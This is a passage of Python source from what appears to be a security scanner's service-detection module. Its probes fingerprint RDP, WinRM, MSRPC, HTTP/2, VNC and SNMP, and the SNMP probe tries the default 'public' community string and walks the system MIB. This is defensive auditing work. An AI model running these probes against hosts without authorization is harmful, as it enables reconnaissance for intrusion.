import base64
import random
import re as _re
import socket
import ssl
import struct
import time
import uuid

import requests

from ...constants import AUTH_SKIPPED
from ...findings import Finding, Severity, probe_result, probe_error
from ...data_minimisation import title_value  # RM-164: target values in titles, minimised under roe_strict
from ... import cvss_vectors as V
from ...cve_db import check_cves, probe_cve_fields
from ..probe_registry import register_probe, CATEGORY_SERVICE_INFO
from ._base import _ServiceProbeBase
from . import ntlmssp
from .. import transport_guard
from ..web.discovery import web_scheme
from ..udp_discovery import (SNMP_SYS_DESCR, STATE_OPEN, UDP_MIN_INTERVAL, ber_int, receive_reply, snmp_response_to,
                             snmp_v2c_get)


BASIC_OVER_HTTP_TITLE = "WinRM offers Basic authentication over HTTP"


class _WalkStopped(Exception):
  """The worker was stopped mid-walk; the walk returns what it read so far."""


class _ServiceInfraMixin(_ServiceProbeBase):
  """RDP, VNC, SNMP, DNS, SMB, WINS, Modbus and Elasticsearch probes."""

  @register_probe(
    display_name="RDP service detection",
    description=(
      "X.224 connection request to detect Remote Desktop Protocol. "
      "Flags exposed RDP (BlueKeep / DejaBlue surface)."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(287, 200),
    default_owasp=("A05:2021", "A07:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
  )
  def _service_info_rdp(self, target, port):  # default port: 3389
    """
    Verify reachability of RDP services without full negotiation.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings = []
    raw = {"banner": None}
    # A port the fingerprint left "unknown" is taken for RDP only when it answers a valid X.224 Connection Confirm.
    expected = ((getattr(self, "state", None) or {}).get("port_protocols") or {}).get(port, "rdp") == "rdp"
    try:
      reply, ntlm = self._rdp_x224(target, port, self._RDP_OFFER_ALL, ntlm=self._auth_exchange_allowed())
    except Exception as e:
      return probe_error(target, port, "RDP", e) if expected else None
    if reply is None and not expected:
      return None
    raw["banner"] = "RDP service open"
    findings.append(Finding(
      severity=Severity.INFO,
      title="RDP service detected",
      description=f"RDP port {port} is open on {target}.",
      evidence=f"TCP connect to {target}:{port} succeeded.",
      confidence="certain",
    ))
    if reply and reply[0] == "selected":  # an X.224 Connection Confirm: a server that speaks RDP
      selected = reply[1]
      raw["selected_protocol"] = self._RDP_PROTOCOLS.get(selected, f"0x{selected:x}")
      if ntlm:
        raw["ntlm"] = ntlm  # version and domain-joined flag only. Samba/xrdp advertise a Windows version: not an OS claim
      elif selected in (2, 8) and not self._auth_exchange_allowed():
        raw["ntlm"] = ntlmssp.SKIPPED
      nla_required = None
      if selected in (0, 1):  # CredSSP was offered and not chosen
        nla_required = False
      elif selected in (2, 8):  # CredSSP chosen: does a TLS-only request still get through?
        again = self._rdp_x224(target, port, self._RDP_OFFER_TLS)[0]
        if again and again[0] == "failure" and again[1] == 5:  # HYBRID_REQUIRED_BY_SERVER
          nla_required = True
        elif again and again[0] == "selected" and again[1] in (0, 1):
          nla_required = False
      if nla_required is not None:
        raw["nla_required"] = nla_required
      if nla_required is False:
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
          title="RDP does not require Network Level Authentication",
          description=f"RDP on {target}:{port} accepts a connection without CredSSP, so the login screen and the "
                      "pre-authentication RDP stack are reachable by anyone who can connect.",
          evidence="The X.224 negotiation was accepted without CredSSP (Network Level Authentication).",
          remediation="Require Network Level Authentication on the server and restrict the RDP port to administration networks.",
          owasp_id="A07:2021",
          cwe_id="CWE-287",
          confidence="certain",
        ))
    elif reply and reply[0] == "failure":
      raw["negotiation_failure"] = reply[1]
    return probe_result(raw_data=raw, findings=findings)

  # RDP_NEG_REQ requestedProtocols: standard RDP security 0, TLS 1, CredSSP 2, CredSSP-EX 8.
  _RDP_OFFER_ALL, _RDP_OFFER_TLS = 0x0B, 0x01
  _RDP_PROTOCOLS = {0: "RDP", 1: "TLS", 2: "CredSSP", 8: "CredSSP-EX"}
  # TPKT (length 19) and an X.224 Connection Request (length indicator 14) with no cookie, then the RDP_NEG_REQ.
  _RDP_REQUEST = b"\x03\x00\x00\x13\x0e\xe0\x00\x00\x00\x00\x00" + struct.pack("<BBH", 1, 0, 8)

  @staticmethod
  def _rdp_confirm(data):
    """`("selected" | "failure", value)` of a well-formed X.224 Connection Confirm, else None.

    TPKT version 3 whose length is the whole message, a length indicator that fills it, the CC code 0xD0 and either no
    negotiation (standard RDP security) or one 8-byte RDP_NEG_RSP (type 2) or RDP_NEG_FAILURE (type 3).
    """
    if (len(data) < 11 or data[0] != 3 or data[1] != 0 or struct.unpack_from(">H", data, 2)[0] != len(data)
        or data[4] != len(data) - 5 or data[5] != 0xD0):
      return None
    if data[4] == 6:
      return "selected", 0
    if data[4] != 14 or data[11] not in (2, 3) or struct.unpack_from("<H", data, 13)[0] != 8:
      return None
    return ("selected" if data[11] == 2 else "failure"), struct.unpack_from("<I", data, 15)[0]

  def _rdp_x224(self, target, port, protocols, ntlm=False):
    """`((kind, value) | None, ntlm info | None)` from one X.224 negotiation offering `protocols`.

    kind is `selected` (an RDP_NEG_RSP: the protocol chosen) or `failure` (an RDP_NEG_FAILURE: its code); None when the
    answer is not a well-formed X.224 Connection Confirm. With `ntlm`, a CredSSP choice continues in TLS with one NTLM
    NEGOTIATE (no AUTHENTICATE) and the CHALLENGE's version is returned. One deadline holds the whole connection,
    the handshake included. A connect error propagates; a later read error ends the read.
    """
    deadline = self._deadline_in(self._target_timeout(6))
    reply = None
    with self._tcp(target, port, 2) as sock:  # a connect error propagates
      try:
        sock.sendall(self._RDP_REQUEST + struct.pack("<I", protocols))
        data = b""
        while len(data) < 4 or len(data) < min(struct.unpack_from(">H", data, 2)[0], 64):  # until the TPKT is complete
          more = self._recv_by(sock, 64 - len(data), deadline)
          if not more:
            break
          data += more
        reply = self._rdp_confirm(data)
        if not (ntlm and reply and reply[0] == "selected" and reply[1] in (2, 8)):
          return reply, None
        sock.settimeout(max(0.05, deadline - time.monotonic()))  # a handshake call is bounded as a whole by this
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        context.check_hostname, context.verify_mode = False, ssl.CERT_NONE
        with context.wrap_socket(sock) as tls:
          tls.sendall(ntlmssp.credssp_request())
          info = ntlmssp.parse_challenge(self._recv_by(tls, 4096, deadline))
        return reply, (info if time.monotonic() <= deadline else None)
      except (OSError, ssl.SSLError):  # a timeout, a reset or a failed handshake: what was read stands
        return reply, None

  _WINRM_PORTS = (5985, 5986)
  _WINRM_SCHEMES = {name.lower(): name for name in ("Basic", "Negotiate", "Kerberos", "NTLM", "CredSSP", "Digest")}
  _WINRM_HEADER_CAP = 8192
  _WINRM_IDENTIFY = (
    b'<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" '
    b'xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/>'
    b'</s:Body></s:Envelope>')

  @staticmethod
  def _winrm_body(headers, rest, cap):
    """The body (at most `cap` bytes) once `rest` holds all of it, None while more bytes are needed, b"" when malformed.

    Chunked is strict: hex sizes, CRLF after each chunk, a final 0-size chunk. Content-Length must be digits.
    Neither header: what has arrived.
    """
    header = dict(headers)
    if "chunked" in header.get("transfer-encoding", "").lower():
      out = b""
      while len(out) < cap:
        line, found, rest = rest.partition(b"\r\n")
        if not found:
          return None
        size = line.split(b";")[0]
        if not _re.fullmatch(rb"[0-9a-fA-F]{1,6}", size):
          return b""
        if int(size, 16) == 0:
          return out
        size = int(size, 16)
        if len(rest) < size + 2:
          return None
        if rest[size:size + 2] != b"\r\n":
          return b""
        out, rest = out + rest[:size], rest[size + 2:]
      return out
    if "content-length" in header:
      if not _re.fullmatch(r"\d{1,9}", header["content-length"]):
        return b""
      size = min(int(header["content-length"]), cap)
      return rest[:size] if len(rest) >= size else None
    return rest[:cap]

  def _winrm_exchange(self, target, port, tls, request, deadline, body_cap=0):
    """`(status, [(lowercase header name, value)], body)` of one HTTP/1.1 request, or None.

    One reader, one deadline: the header block is capped at `_WINRM_HEADER_CAP` bytes and the body (Identify only) at
    `body_cap`; a response that does not finish inside them, or the deadline, gives None.
    """
    try:
      with self._tcp(target, port, 3, deadline=deadline) as sock:
        if tls:
          context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
          context.check_hostname, context.verify_mode = False, ssl.CERT_NONE
          sock.settimeout(max(0.05, deadline - time.monotonic()))
          sock = context.wrap_socket(sock)
        sock.sendall(request)
        buf = b""
        while len(buf) <= self._WINRM_HEADER_CAP + body_cap + 64:
          head, found, rest = buf.partition(b"\r\n\r\n")
          if found:
            lines = head.decode("latin-1").split("\r\n")
            status = _re.match(r"HTTP/1\.[01] (\d{3})", lines[0])
            if not status or len(head) > self._WINRM_HEADER_CAP:
              return None
            headers = [(n.strip().lower(), v.strip()) for n, _, v in (line.partition(":") for line in lines[1:])]
            body = self._winrm_body(headers, rest, body_cap) if body_cap else b""
            if body is not None:
              return int(status.group(1)), headers, body
          elif len(buf) > self._WINRM_HEADER_CAP:
            return None
          more = self._recv_by(sock, 4096, deadline)
          if not more:
            break
          buf += more
    except (OSError, ssl.SSLError):
      pass
    return None

  @register_probe(
    display_name="WinRM service detection",
    description=(
      "GET /wsman with no credential to read the authentication schemes of a WinRM listener (HTTP.sys); a listener "
      "that does not answer 401 gets the fixed anonymous WS-Management Identify request. Basic offered over plain "
      "HTTP is High. A Negotiate scheme gets one NTLM NEGOTIATE for the Windows build (never under auth_only); "
      "no AUTHENTICATE message is sent."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(319, 200),
    default_owasp=("A02:2021", "A07:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
  )
  def _service_info_winrm(self, target, port):  # default ports: 5985 (HTTP), 5986 (HTTPS)
    """
    Read the authentication schemes of `GET /wsman` on a WinRM port, or the anonymous Identify answer.

    Sent, all on one total deadline: `GET /wsman` with no credential; then, only when that was not a 401 with an
    allow-listed scheme, `POST /wsman-anon/identify` with the constant Identify body (no Authorization header); and,
    only when Negotiate was offered and `credential_attempts` is not `auth_only`, one `GET /wsman` with
    `Authorization: Negotiate <NTLM NEGOTIATE>`. A host is WinRM when the 401 comes with `Server: Microsoft-HTTPAPI`, or
    the Identify answer is an IdentifyResponse from Microsoft. Only allow-listed scheme names, the vendor and the
    version digits are kept.
    """
    if port not in self._WINRM_PORTS:
      return None
    tls = port == 5986 or web_scheme(self, port) == "https"
    deadline = self._deadline_in(self._target_timeout(8))
    policy = transport_guard.current()
    ua = getattr(self, "scanner_user_agent", "") or (policy.user_agent if policy else "") or ""
    ua = "" if "\r" in ua or "\n" in ua else ua  # a header value never carries a line break

    def schemes_of(headers):
      found = []
      for name, value in headers:
        token = self._WINRM_SCHEMES.get(value.split()[0].lower()) if name == "www-authenticate" and value.split() else None
        if token and token not in found and len(found) < 6:
          found.append(token)
      return found

    def request(method, path, extra="", body=b""):
      length = f"Content-Length: {len(body)}\r\nContent-Type: application/soap+xml;charset=UTF-8\r\n" if body else ""
      head = (f"{method} {path} HTTP/1.1\r\nHost: {target}:{port}\r\n" + (f"User-Agent: {ua}\r\n" if ua else "")
              + f"Connection: close\r\n{extra}{length}\r\n")
      return head.encode("latin-1", "replace") + body

    empty = probe_result(raw_data={"banner": None}, findings=[])
    answer = first = self._winrm_exchange(target, port, tls, request("GET", "/wsman"), deadline)
    if first is None:
      return empty
    if not (first[0] == 401 and schemes_of(first[1])):  # no usable 401 (a 405, say): the anonymous Identify request
      for path in ("/wsman-anon/identify", "/wsman"):  # the task's read limits list it; at most two POSTs
        answer = self._winrm_exchange(target, port, tls, request("POST", path, body=self._WINRM_IDENTIFY), deadline,
                                      body_cap=16384)
        if not (answer and answer[0] == 404):  # a 404 on the anonymous path tries the same body on /wsman
          break
      if not answer:
        return empty
    status, headers, body = answer
    schemes = schemes_of(headers)
    raw, findings = {"banner": "WinRM answers on /wsman"}, []
    if status == 401 and schemes and "microsoft-httpapi" in dict(headers).get("server", "").lower():
      raw["auth_schemes"] = schemes
      via = "GET /wsman" if answer is first else "The Identify POST"
      evidence = f"{via} answered 401 from HTTP.sys with a WWW-Authenticate header."
      description = f"WinRM answers on {target}:{port} and offers {', '.join(schemes)} authentication."
      if "Negotiate" in schemes and answer is first:
        if not self._auth_exchange_allowed():
          raw["ntlm"] = ntlmssp.SKIPPED
        else:
          token = base64.b64encode(ntlmssp.NEGOTIATE).decode()
          second = self._winrm_exchange(target, port, tls, request("GET", "/wsman", f"Authorization: Negotiate {token}\r\n"),
                                        deadline)
          parts = next((v.split() for n, v in (second[1] if second else ()) if n == "www-authenticate"
                        and v.split()[:1] == ["Negotiate"]), [])
          try:
            raw["ntlm"] = ntlmssp.parse_challenge(base64.b64decode(parts[1] + "==")) if len(parts) == 2 else None
          except ValueError:  # a token that is not base64: no build, the schemes stand
            pass
          if raw.get("ntlm") is None:
            raw.pop("ntlm", None)
    elif status == 200 and b"IdentifyResponse" in body and _re.search(rb"ProductVendor>\s*Microsoft", body):
      schemes = []
      version = _re.search(rb"ProductVersion>\s*OS:\s*(\d+\.\d+\.\d+)", body)
      raw["identify"] = {"vendor": "Microsoft", "version": version.group(1).decode() if version else None}
      evidence = "The anonymous WS-Management Identify request was answered with an IdentifyResponse from Microsoft."
      description = f"WinRM answers the anonymous Identify request on {target}:{port}."
    else:
      return empty
    findings.append(Finding(
      severity=Severity.INFO, title="WinRM service detected", description=description, evidence=evidence,
      confidence="certain"))
    if "Basic" in schemes and not tls:
      findings.append(Finding(
        severity=Severity.HIGH, cvss_vector=V.SENSITIVE_DATA_EXPOSED, title=BASIC_OVER_HTTP_TITLE,
        description=f"WinRM on {target}:{port} accepts Basic authentication on a plain HTTP listener, so a password "
                    "crosses the network as readable text. No login was attempted.",
        evidence="WinRM over http answered with a Basic scheme in WWW-Authenticate.",
        remediation="Turn off Basic authentication and unencrypted traffic for WinRM, or use the HTTPS listener only.",
        owasp_id="A02:2021", cwe_id="CWE-319", confidence="certain"))
    return probe_result(raw_data=raw, findings=findings)

  # DCE/RPC bind (72 bytes) to the endpoint mapper interface (e1af8308-...-08002b14a0fa v3) with NDR transfer syntax.
  _MSRPC_BIND = (
    struct.pack("<BBBBBBBBHHI", 5, 0, 11, 3, 0x10, 0, 0, 0, 72, 0, 1)
    + struct.pack("<HHIBBH", 4280, 4280, 0, 1, 0, 0) + struct.pack("<HBB", 0, 1, 0)
    + uuid.UUID("e1af8308-5d1f-11c9-91a4-08002b14a0fa").bytes_le + struct.pack("<I", 3)
    + uuid.UUID("8a885d04-1ceb-11c9-9fe8-08002b104860").bytes_le + struct.pack("<I", 2))

  @register_probe(
    display_name="MSRPC endpoint mapper detection",
    description=(
      "One DCE/RPC bind to the endpoint mapper interface; a bind_ack or bind_nak proves the service. "
      "No request PDU is sent, so no endpoint is listed."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(200,),
    default_owasp=("A05:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N",
  )
  def _service_info_msrpc(self, target, port):  # default port: 135
    """Presence of an MSRPC endpoint mapper: the bind answer's PDU type (12 bind_ack or 13 bind_nak) is the whole result."""
    try:
      reply = self._ask(target, port, self._MSRPC_BIND, 5)
    except Exception as e:
      return probe_error(target, port, "MSRPC", e)
    if len(reply) < 16 or reply[0] != 5 or reply[2] not in (12, 13):
      return probe_result(raw_data={"banner": None}, findings=[])
    return probe_result(raw_data={"banner": "MSRPC endpoint mapper"}, findings=[Finding(
      severity=Severity.LOW, cvss_vector=V.INFO_DISCLOSURE_LOW, title="MSRPC endpoint mapper is reachable",
      description=f"The RPC endpoint mapper on {target}:{port} answers a DCE/RPC bind. It lists the services a host "
                  "offers and is a lateral-movement surface; no endpoint was listed.",
      evidence="A DCE/RPC bind to the endpoint mapper interface was answered with a bind_ack or bind_nak PDU.",
      remediation="Block TCP 135 from untrusted networks.", cwe_id="CWE-200", confidence="certain")])

  _H2C_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + b"\x00\x00\x00\x04\x00\x00\x00\x00\x00"  # preface, empty SETTINGS

  @register_probe(
    display_name="Cleartext HTTP/2 endpoint detection",
    description=(
      "Sends the HTTP/2 client preface and an empty SETTINGS frame to a port no other probe identified. A SETTINGS "
      "answer proves a cleartext HTTP/2 (gRPC) listener; no HEADERS frame and no call is sent, and no product is named."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(306, 319),
    default_owasp=("A05:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N",
  )
  def _service_info_h2c(self, target, port):  # runs only on ports whose protocol is "unknown"
    """A cleartext HTTP/2 listener: a SETTINGS frame (type 4, stream 0) in answer to the preface is the whole proof."""
    try:
      reply = self._ask(target, port, self._H2C_PREFACE, 5)
    except OSError:
      reply = b""
    if len(reply) < 9 or reply[3] != 4 or reply[5:9] != b"\x00\x00\x00\x00" or reply[4] & 1:
      return probe_result(raw_data={"banner": None}, findings=[])
    raw = {"banner": "HTTP/2 cleartext (h2c) SETTINGS frame"}
    if port == 1234:
      raw["port_convention"] = "buildkit"  # the usual BuildKit TCP port: a hint for the reader, not an identification
    return probe_result(raw_data=raw, findings=[Finding(
      severity=Severity.LOW, cvss_vector=V.INFO_DISCLOSURE_LOW,
      title="Cleartext HTTP/2 (gRPC) endpoint answers without TLS or login",
      description=f"{target}:{port} answers the HTTP/2 client preface with a SETTINGS frame and no TLS. Control APIs "
                  "such as container build daemons use this transport; no request was made, so what it serves "
                  "and whether it needs authentication was not tested.",
      evidence="The HTTP/2 client preface was answered with a SETTINGS frame on a plain TCP connection.",
      remediation="Bind the service to a local socket or a private interface, or require mutual TLS.",
      cwe_id="CWE-319", confidence="firm")])

  @register_probe(
    display_name="VNC service detection",
    description=(
      "RFB protocol handshake to detect VNC. Identifies security "
      "type (None, VNC password, TLS, ARD, etc.) — None auth is "
      "always reported critical."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(287, 326),
    default_owasp=("A07:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _service_info_vnc(self, target, port):  # default port: 5900
    """
    VNC handshake: read version banner, negotiate security types.

    Security types:
      1 (None)       → CRITICAL: unauthenticated desktop access
      2 (VNC Auth)   → MEDIUM: DES-based, max 8-char password
      19 (VeNCrypt)  → INFO: TLS-secured
      Other          → LOW: unknown auth type

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings = []
    raw = {"banner": None, "security_types": []}

    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      sock.settimeout(self._target_timeout(3))
      sock.connect((target, port))

      # Read server banner (e.g. "RFB 003.008\n")
      banner = sock.recv(12).decode('ascii', errors='ignore').strip()
      raw["banner"] = banner

      if not banner.startswith("RFB"):
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
          # The banner is per-connection bytes and the title is the last-resort
          # identity discriminator for a locationless finding — interpolating
          # the banner re-keyed this finding on every scan, and put volatile
          # bytes into the dedup key via `evidence` too. The observed banner is
          # preserved in raw_data["banner"], where it belongs.
          title="VNC service detected with a non-standard banner",
          description="VNC port open but banner is non-standard.",
          evidence="The first bytes read from the socket are not an RFB protocol header.",
          remediation="Restrict VNC access to trusted networks or use SSH tunneling.",
          confidence="tentative",
        ))
        sock.close()
        return probe_result(raw_data=raw, findings=findings)

      # Echo version back to negotiate
      sock.sendall(banner.encode('ascii') + b"\n")

      # Read security type list
      sec_data = sock.recv(64)
      sec_types = []
      if len(sec_data) >= 1:
        num_types = sec_data[0]
        if num_types > 0 and len(sec_data) >= 1 + num_types:
          sec_types = list(sec_data[1:1 + num_types])
      raw["security_types"] = sec_types
      sock.close()

      _VNC_TYPE_NAMES = {1: "None", 2: "VNC Auth", 19: "VeNCrypt", 16: "Tight"}
      type_labels = [f"{t}({_VNC_TYPE_NAMES.get(t, 'unknown')})" for t in sec_types]
      raw["security_type_labels"] = type_labels

      if 1 in sec_types:
        findings.append(Finding(
          severity=Severity.CRITICAL,
          title="VNC unauthenticated access (security type None)",
          description=f"VNC on {target}:{port} allows connections without authentication.",
          evidence=f"The RFB handshake advertised security types: {type_labels}",
          remediation="Disable security type None and require VNC Auth or VeNCrypt.",
          owasp_id="A07:2021",
          cwe_id="CWE-287",
          confidence="certain",
        ))
      if 2 in sec_types:
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.WEAK_TRANSPORT,
          title="VNC password auth (DES-based, max 8 chars)",
          description=f"VNC Auth uses DES encryption with a maximum 8-character password.",
          evidence=f"The RFB handshake advertised security types: {type_labels}",
          remediation="Use VeNCrypt (TLS) or SSH tunneling instead of plain VNC Auth.",
          owasp_id="A02:2021",
          cwe_id="CWE-326",
          confidence="certain",
        ))
      if 19 in sec_types:
        findings.append(Finding(
          severity=Severity.INFO,
          title="VNC VeNCrypt (TLS-secured)",
          description="VeNCrypt provides TLS-secured VNC connections.",
          evidence=f"The RFB handshake advertised security types: {type_labels}",
          confidence="certain",
        ))
      if not sec_types:
        findings.append(Finding(
          severity=Severity.MEDIUM,
          cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
          title="VNC service exposed (security types unparsed)",
          description="VNC protocol banner detected but security types could not be parsed.",
          evidence="An RFB banner was received but the security-type list could not be parsed.",
          remediation="Restrict VNC access to trusted networks.",
          confidence="firm",
        ))

    except Exception as e:
      return probe_error(target, port, "VNC", e)

    return probe_result(raw_data=raw, findings=findings)


  @register_probe(
    display_name="SNMP service detection",
    description=(
      "SNMPv2c GET of sysDescr with the default community (public) on UDP 161, run by UDP discovery and "
      "sent only when active_auth is on. Walks system MIB to detect ICS/SCADA indicators and leaked interface IPs."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(287, 200),
    default_owasp=("A05:2021", "A07:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
  )
  def _service_info_snmp(self, target, port):  # default port: 161
    """
    Attempt SNMP community string disclosure using 'public'.

    RM-165 (I-224): a well-formed SNMPv2c GET, the reply decoded as BER. UDP discovery runs it on UDP 161
    (`raw_data["udp_state"]` is `open` on any reply); it is never dispatched on a TCP port.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    if not self._login_attempts_allowed():
      return probe_result(raw_data={"banner": None, "auth_control": dict(AUTH_SKIPPED)}, findings=[])
    findings = []
    raw = {"banner": None}
    sock = None
    sent = False
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      sock.settimeout(self._target_timeout(2))
      request_id = random.randint(1, 0x7FFFFFFF)
      sock.sendto(snmp_v2c_get("public", request_id=request_id), (target, port))
      sent = True
      # A reply counts only from the target, and only as a GetResponse with our request id.
      data = receive_reply(sock, target, lambda data: snmp_response_to(data, request_id) is not None)
      if data is None:
        raise socket.timeout()
      reply = snmp_response_to(data, request_id)
      raw["udp_state"] = STATE_OPEN
      # A v1/v2c agent drops a request with a wrong community, so a GetResponse is the acceptance.
      if reply["community"] == b"public" and not reply["error_status"]:
        descr = next((value for oid, value in reply["values"] if oid == SNMP_SYS_DESCR), b"")
        raw["banner"] = ''.join(chr(b) if 32 <= b < 127 else '.' for b in descr).strip()[:120] or None
        findings.append(Finding(
          severity=Severity.HIGH,
          title="SNMP default community string 'public' accepted",
          description="SNMP agent responds to the default 'public' community string, "
                      "allowing unauthenticated read access to device configuration and network data.",
          # The raw response bytes are per-request data; they are preserved in
          # raw_data. Evidence states the stable fact the finding rests on.
          evidence="SNMPv2c GET with community string 'public' returned a valid response.",
          remediation="Change the community string from 'public' to a strong value; migrate to SNMPv3.",
          owasp_id="A07:2021",
          cwe_id="CWE-798",
          confidence="certain",
        ))
        # Walk system MIB for additional intel
        mib_result = self._snmp_walk_system_mib(target, port)
        if mib_result:
          sys_info = mib_result.get("system", {})
          raw.update(sys_info)
          findings.extend(mib_result.get("findings", []))
      else:
        readable = ''.join(chr(b) if 32 <= b < 127 else '.' for b in data)
        raw["banner"] = readable.strip()[:120]
        findings.append(Finding(
          severity=Severity.INFO,
          title="SNMP service responded",
          description=f"SNMP agent on {target}:{port} responded but did not accept 'public' community.",
          # The raw response is preserved in raw_data["banner"] just above.
          evidence="The agent responded to SNMP but rejected the 'public' community string.",
          confidence="firm",
        ))
    except socket.timeout:
      return probe_error(target, port, "SNMP", Exception("timed out"))
    except Exception as e:
      if isinstance(e, OSError) and not sent:
        raise  # nothing went out (a transport-guard refusal): UDP discovery records no port state
      return probe_error(target, port, "SNMP", e)
    finally:
      if sock is not None:
        sock.close()
    return probe_result(raw_data=raw, findings=findings)

  # -- SNMP MIB walk helpers ------------------------------------------------

  _ICS_KEYWORDS = frozenset({
    "siemens", "simatic", "schneider", "allen-bradley", "honeywell",
    "abb", "modicon", "rockwell", "yokogawa", "emerson", "ge fanuc",
  })

  def _is_ics_indicator(self, text):
    lower = text.lower()
    return any(kw in lower for kw in self._ICS_KEYWORDS)

  @staticmethod
  def _snmp_encode_oid(oid_str):
    parts = [int(p) for p in oid_str.split(".")]
    body = bytes([40 * parts[0] + parts[1]])
    for v in parts[2:]:
      if v < 128:
        body += bytes([v])
      else:
        chunks = []
        chunks.append(v & 0x7F)
        v >>= 7
        while v:
          chunks.append(0x80 | (v & 0x7F))
          v >>= 7
        body += bytes(reversed(chunks))
    return body

  def _snmp_build_getnext(self, community, oid_str, request_id=1):
    oid_body = self._snmp_encode_oid(oid_str)
    oid_tlv = bytes([0x06, len(oid_body)]) + oid_body
    varbind = bytes([0x30, len(oid_tlv) + 2]) + oid_tlv + b"\x05\x00"
    varbind_seq = bytes([0x30, len(varbind)]) + varbind
    req_id = ber_int(request_id)
    err_status = b"\x02\x01\x00"
    err_index = b"\x02\x01\x00"
    pdu_body = req_id + err_status + err_index + varbind_seq
    pdu = bytes([0xA1, len(pdu_body)]) + pdu_body
    version = b"\x02\x01\x00"
    comm = bytes([0x04, len(community)]) + community.encode()
    inner = version + comm + pdu
    return bytes([0x30, len(inner)]) + inner

  @staticmethod
  def _snmp_parse_response(data):
    try:
      pos = 0
      if data[pos] != 0x30:
        return None, None
      pos += 2  # skip SEQUENCE tag + length
      # skip version
      if data[pos] != 0x02:
        return None, None
      pos += 2 + data[pos + 1]
      # skip community
      if data[pos] != 0x04:
        return None, None
      pos += 2 + data[pos + 1]
      # response PDU (0xA2)
      if data[pos] != 0xA2:
        return None, None
      pos += 2
      # skip request-id, error-status, error-index (3 integers)
      for _ in range(3):
        pos += 2 + data[pos + 1]
      # varbind list SEQUENCE
      pos += 2  # skip SEQUENCE tag + length
      # first varbind SEQUENCE
      pos += 2  # skip SEQUENCE tag + length
      # OID
      if data[pos] != 0x06:
        return None, None
      oid_len = data[pos + 1]
      oid_bytes = data[pos + 2: pos + 2 + oid_len]
      # decode OID
      parts = [str(oid_bytes[0] // 40), str(oid_bytes[0] % 40)]
      i = 1
      while i < len(oid_bytes):
        if oid_bytes[i] < 128:
          parts.append(str(oid_bytes[i]))
          i += 1
        else:
          val = 0
          while i < len(oid_bytes) and oid_bytes[i] & 0x80:
            val = (val << 7) | (oid_bytes[i] & 0x7F)
            i += 1
          if i < len(oid_bytes):
            val = (val << 7) | oid_bytes[i]
            i += 1
          parts.append(str(val))
      oid_str = ".".join(parts)
      pos += 2 + oid_len
      # value
      val_tag = data[pos]
      val_len = data[pos + 1]
      val_raw = data[pos + 2: pos + 2 + val_len]
      if val_tag == 0x04:  # OCTET STRING
        value = val_raw.decode("utf-8", errors="replace")
      elif val_tag == 0x02:  # INTEGER
        value = str(int.from_bytes(val_raw, "big", signed=True))
      elif val_tag == 0x43:  # TimeTicks
        value = str(int.from_bytes(val_raw, "big"))
      elif val_tag == 0x40:  # IpAddress (APPLICATION 0)
        if len(val_raw) == 4:
          value = ".".join(str(b) for b in val_raw)
        else:
          value = val_raw.hex()
      else:
        value = val_raw.hex()
      return oid_str, value
    except Exception:
      return None, None

  _SYSTEM_OID_NAMES = {
    "1.3.6.1.2.1.1.1": "sysDescr",
    "1.3.6.1.2.1.1.3": "sysUpTime",
    "1.3.6.1.2.1.1.4": "sysContact",
    "1.3.6.1.2.1.1.5": "sysName",
    "1.3.6.1.2.1.1.6": "sysLocation",
  }

  def _snmp_walk_system_mib(self, target, port):
    import ipaddress as _ipaddress
    system = {}
    walk_findings = []
    sock = None
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
      sock.settimeout(self._target_timeout(2))

      def _walk(prefix):
        oid = prefix
        results = []
        for _ in range(20):
          # RM-165: the UDP rate cap between GETNEXTs; a stop ends the whole walk.
          stop_event = getattr(self, "stop_event", None)
          if stop_event is not None and stop_event.wait(UDP_MIN_INTERVAL):
            raise _WalkStopped()
          request_id = random.randint(1, 0x7FFFFFFF)
          sock.sendto(self._snmp_build_getnext("public", oid, request_id), (target, port))
          # Only the target's reply to this GETNEXT: a foreign or stale datagram is skipped (bounded reads).
          resp = receive_reply(sock, target, lambda data: snmp_response_to(data, request_id) is not None)
          if resp is None:
            break
          resp_oid, resp_val = self._snmp_parse_response(resp)
          if resp_oid is None or not resp_oid.startswith(prefix + "."):
            break
          results.append((resp_oid, resp_val))
          oid = resp_oid
        return results

      # Walk system MIB subtree
